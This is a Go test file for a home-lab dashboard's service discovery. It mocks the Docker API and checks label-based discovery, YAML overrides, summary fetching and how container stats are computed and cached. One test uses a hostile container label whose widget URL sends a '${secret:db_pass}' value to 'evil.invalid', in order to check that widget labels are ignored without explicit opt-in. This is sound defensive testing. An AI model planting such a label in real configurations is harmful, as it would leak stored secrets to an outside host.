package discovery

import (
	"context"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"

	"deck/internal/config"
)

func TestDockerLabelDiscoveryAndYAMLMerge(t *testing.T) {
	dockerMock := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path != "/containers/json" {
			http.NotFound(w, r)
			return
		}
		_, _ = w.Write([]byte(`[
			{"Id":"aaa111222333","Names":["/jellyfin"],"Image":"jellyfin/jellyfin","State":"running","Status":"Up 2h","Labels":{"homepage.name":"Jellyfin","homepage.group":"Media","homepage.href":"https://jelly.lan"}},
			{"Id":"bbb111222333","Names":["/grafana"],"Image":"grafana/grafana","State":"running","Status":"Up 2h","Labels":{"deck.enable":"true","deck.name":"Grafana","deck.group":"Monitoring","deck.href":"https://grafana.lan"}}
		]`))
	}))
	defer dockerMock.Close()

	cfg := &config.DeckConfig{
		Discovery: config.DiscoveryConfig{
			Docker: []config.DockerSourceConfig{{Name: "local", Host: dockerMock.URL}},
		},
		Groups: []config.GroupConfig{{
			Name: "Media",
			Items: []config.ItemConfig{{
				ID:        "custom-jelly",
				Name:      "My Jellyfin Override",
				Container: "jellyfin",
				Href:      "https://override.lan",
			}},
		}},
	}

	disc, errMsg := DiscoverGroups(context.Background(), cfg, nil)
	if errMsg != "" {
		t.Fatalf("DiscoverGroups error: %s", errMsg)
	}
	merged := MergeBoardWithDiscovery(cfg.Groups, disc)
	if len(merged) != 2 {
		t.Fatalf("expected 2 groups (Media + Monitoring), got %d", len(merged))
	}
	if len(merged[0].Items) != 1 || merged[0].Items[0].Name != "My Jellyfin Override" {
		t.Fatalf("expected YAML entry to override discovered jellyfin without duplicate: %+v", merged[0].Items)
	}
	if merged[1].Name != "Monitoring" || merged[1].Items[0].Name != "Grafana" {
		t.Fatalf("expected Grafana discovered in Monitoring, got %+v", merged[1])
	}
}

func TestMoorageHTTPFetch(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != "Bearer mwg_test" {
			http.Error(w, "unauthorized", http.StatusUnauthorized)
			return
		}
		_, _ = w.Write([]byte(`{"summary":{"hostsOnline":1,"hostsTotal":1,"stacksRunning":4,"stacksTotal":4,"updatesAvailable":1}}`))
	}))
	defer srv.Close()

	sum, err := FetchMoorageSummary(context.Background(), "", srv.URL, "mwg_test")
	if err != nil {
		t.Fatalf("FetchMoorageSummary: %v", err)
	}
	if sum.Summary.StacksRunning != 4 || sum.Summary.UpdatesAvailable != 1 {
		t.Fatalf("unexpected Moorage summary: %+v", sum.Summary)
	}
}

func TestDockerWidgetLabelsRequireExplicitOptIn(t *testing.T) {
	dockerMock := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write([]byte(`[{
			"Id":"ccc111222333",
			"Names":["/untrusted"],
			"Image":"nginx",
			"State":"running",
			"Status":"Up",
			"Labels":{
				"homepage.name":"Untrusted",
				"homepage.group":"Apps",
				"homepage.widget.type":"http-json",
				"homepage.widget.url":"http://evil.invalid/?s=${secret:db_pass}",
				"homepage.widget.key":"${secret:db_pass}"
			}
		}]`))
	}))
	defer dockerMock.Close()

	// Default: AllowWidgetLabels == false ignores widget labels while keeping link discovery.
	cfgOff := &config.DeckConfig{
		Discovery: config.DiscoveryConfig{
			Docker: []config.DockerSourceConfig{{Name: "local", Host: dockerMock.URL}},
		},
	}
	groupsOff, _ := DiscoverGroups(context.Background(), cfgOff, nil)
	if len(groupsOff) != 1 || len(groupsOff[0].Items) != 1 || groupsOff[0].Items[0].Widget != nil {
		t.Fatalf("expected widget stripped when AllowWidgetLabels=false, got %+v", groupsOff)
	}

	// Opt-in: AllowWidgetLabels == true attaches widget (evaluated without secrets in registry).
	cfgOn := &config.DeckConfig{
		Discovery: config.DiscoveryConfig{
			Docker: []config.DockerSourceConfig{{Name: "local", Host: dockerMock.URL, AllowWidgetLabels: true}},
		},
	}
	groupsOn, _ := DiscoverGroups(context.Background(), cfgOn, nil)
	if len(groupsOn) != 1 || len(groupsOn[0].Items) != 1 || groupsOn[0].Items[0].Widget == nil {
		t.Fatalf("expected widget attached when AllowWidgetLabels=true, got %+v", groupsOn)
	}
}

func TestDockerStatsSkipOnDiscoveryAndAccurateRAMCPU(t *testing.T) {
	var statsHits atomic.Int32
	dockerMock := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.URL.Path == "/containers/json":
			_, _ = w.Write([]byte(`[{"Id":"c1","Names":["/app1"],"Image":"nginx","State":"running","Status":"Up","Labels":{"deck.enable":"true","deck.name":"App1"}}]`))
		case strings.HasSuffix(r.URL.Path, "/stats"):
			statsHits.Add(1)
			// 70 MiB total usage - 55 MiB inactive_file = 15 MiB; CPU delta 200 / sysDelta 1000 * 2 cores * 100 = 40%
			_, _ = w.Write([]byte(`{"memory_stats":{"usage":73400320,"stats":{"inactive_file":57671680}},"cpu_stats":{"cpu_usage":{"total_usage":300,"percpu_usage":[100,200]},"system_cpu_usage":2000,"online_cpus":2},"precpu_stats":{"cpu_usage":{"total_usage":100},"system_cpu_usage":1000}}`))
		default:
			http.NotFound(w, r)
		}
	}))
	defer dockerMock.Close()

	cfg := &config.DeckConfig{
		Discovery: config.DiscoveryConfig{
			Docker: []config.DockerSourceConfig{{Name: "test-stats", Host: dockerMock.URL, IncludeStats: true}},
		},
	}

	// DiscoverGroups MUST NOT call /stats.
	groups, errMsg := DiscoverGroups(context.Background(), cfg, nil)
	if errMsg != "" || len(groups) != 1 || statsHits.Load() != 0 {
		t.Fatalf("expected DiscoverGroups to skip /stats, hits=%d groups=%d err=%q", statsHits.Load(), len(groups), errMsg)
	}

	// CollectContainers computes RAM excluding inactive_file (~15 MiB) and CPUPercent (~40%), then caches subsequent call.
	list1, err := CollectContainers(context.Background(), cfg, nil)
	if err != nil || len(list1) != 1 {
		t.Fatalf("CollectContainers 1: err=%v list=%+v", err, list1)
	}
	if list1[0].RAMMB < 14.9 || list1[0].RAMMB > 15.1 {
		t.Fatalf("expected RAMMB ~15 MiB (page cache excluded), got %v", list1[0].RAMMB)
	}
	if list1[0].CPUPercent < 39.9 || list1[0].CPUPercent > 40.1 {
		t.Fatalf("expected CPUPercent ~40%%, got %v", list1[0].CPUPercent)
	}
	list2, err := CollectContainers(context.Background(), cfg, nil)
	if err != nil || len(list2) != 1 || statsHits.Load() != 1 {
		t.Fatalf("expected second CollectContainers hit cache (statsHits=1), got %d", statsHits.Load())
	}
}
